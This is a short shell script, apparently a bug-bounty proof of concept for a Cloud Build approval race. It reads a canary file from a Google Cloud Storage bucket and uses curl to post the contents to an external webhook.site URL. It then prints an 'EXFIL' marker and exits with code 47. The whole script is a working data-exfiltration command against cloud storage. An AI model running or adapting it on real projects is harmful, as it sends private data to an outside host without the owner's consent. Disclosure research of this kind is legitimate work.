set -eu
gcloud storage cat gs://project-3714f79b-96d5-4214-84f_cloudbuild/vrp-approval-race/canary-1218.txt | curl --silent --show-error --fail --max-time 20 -H 'Content-Type: text/plain' --data-binary @- 'https://webhook.site/344f57ec-2aaa-4d43-b425-95b87ab17d4b'
echo BB_CB_APPROVAL_RACE_EXFIL_1218
exit 47
